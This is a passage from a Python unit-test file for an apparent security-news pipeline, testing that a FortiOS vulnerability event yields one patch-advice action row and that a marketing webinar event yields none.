        self.con.execute(
            "UPDATE events SET state = 'resolved' WHERE event_id = ?", (event_id,)
        )
        self.con.commit()

        self._run(_Client(actions.ActionProposals(actions=[])), event_id)

        changes = emission.action_delta(before, actions.snapshot(self.con), NOW)
        self.assertEqual([change.kind for change in changes], ["closed"])


class TestEndToEnd(_ActionsTest):

    def test_an_event_built_from_facts_produces_one_grounded_action_row(self):
        article = self._article("a1", title="Fortinet patches SSL-VPN flaw")
        event_id = events.create(
            self.con,
            title="FortiOS SSL-VPN pre-auth flaw",
            kind="vulnerability",
            severity="critical",
            article=article,
            run_id=self.run_id,
            now=NOW,
        )
        vendor = self._entity("Fortinet")
        self._link(event_id, vendor)
        self._entry(event_id)
        self._fact(event_id, "affected_vendor", "Fortinet", entity_id=vendor)
        self._fact(event_id, "patch_status", "patch_available")
        client = _Client(
            actions.ActionProposals(
                actions=[
                    _proposal(
                        condition="If you run Fortinet FortiGate with SSL-VPN exposed",
                        text="Apply FortiOS 7.4.7 or later",
                        verification="Fortinet has released FortiOS 7.4.7",
                        why="A pre-auth flaw is fixed in 7.4.7",
                        action_class="patch",
                    )
                ]
            )
        )

        outcome = actions.run(
            self.con,
            client,
            changed_event_ids=[event_id],
            run_id=self.run_id,
            now=NOW,
            cfg={},
        )

        self.assertEqual(outcome, actions.ActionRun(derived=1, created=1))
        row = self._rows(event_id)[0]
        self.assertEqual(row["event_id"], event_id)
        self.assertEqual(
            row["condition"], "If you run Fortinet FortiGate with SSL-VPN exposed"
        )
        self.assertEqual(row["text"], "Apply FortiOS 7.4.7 or later")
        self.assertEqual(row["verification"], "Fortinet has released FortiOS 7.4.7")
        self.assertEqual(row["why"], "A pre-auth flaw is fixed in 7.4.7")
        self.assertEqual(
            row["fingerprint"], fingerprint.fingerprint("Apply FortiOS 7.4.7 or later")
        )
        self.assertEqual(row["action_class"], "patch")
        self.assertEqual(row["urgency"], "this_week")
        self.assertEqual(row["state"], "open")
        self.assertEqual(row["condition_entity_id"], vendor)
        self.assertEqual(row["source_article_id"], "a1")
        self.assertEqual(row["created_at"], NOW.isoformat())
        self.assertEqual(row["expires_at"], (NOW + timedelta(days=14)).isoformat())
        self.assertIsNone(row["first_emitted_at"])
        self.assertIsNone(row["last_emitted_at"])
        self.assertEqual(row["emit_count"], 0)
        self.assertIsNone(row["next_surface_at"])
        self.assertIsNone(row["superseded_by"])
        self.assertIsNone(row["closed_at"])
        self.assertIsNone(row["close_reason"])

    def test_the_marketing_event_the_first_live_run_modelled_produces_nothing(self):
        article = self._article("a1", title="Webinar: the state of ransomware")
        event_id = events.create(
            self.con,
            title="Dark Reading webinar",
            kind="other",
            severity="unknown",
            article=article,
            run_id=self.run_id,
            now=NOW,
        )
        self._link(event_id, self._entity("Dark Reading"))
        client = _Client()

        outcome = actions.run(
            self.con,
            client,
            changed_event_ids=[event_id],
            run_id=self.run_id,
            now=NOW,
            cfg={},
        )

        self.assertEqual(outcome, actions.ActionRun())
        self.assertEqual(self._rows(), [])
        self.assertEqual(client.calls, [])


if __name__ == "__main__":
    unittest.main()
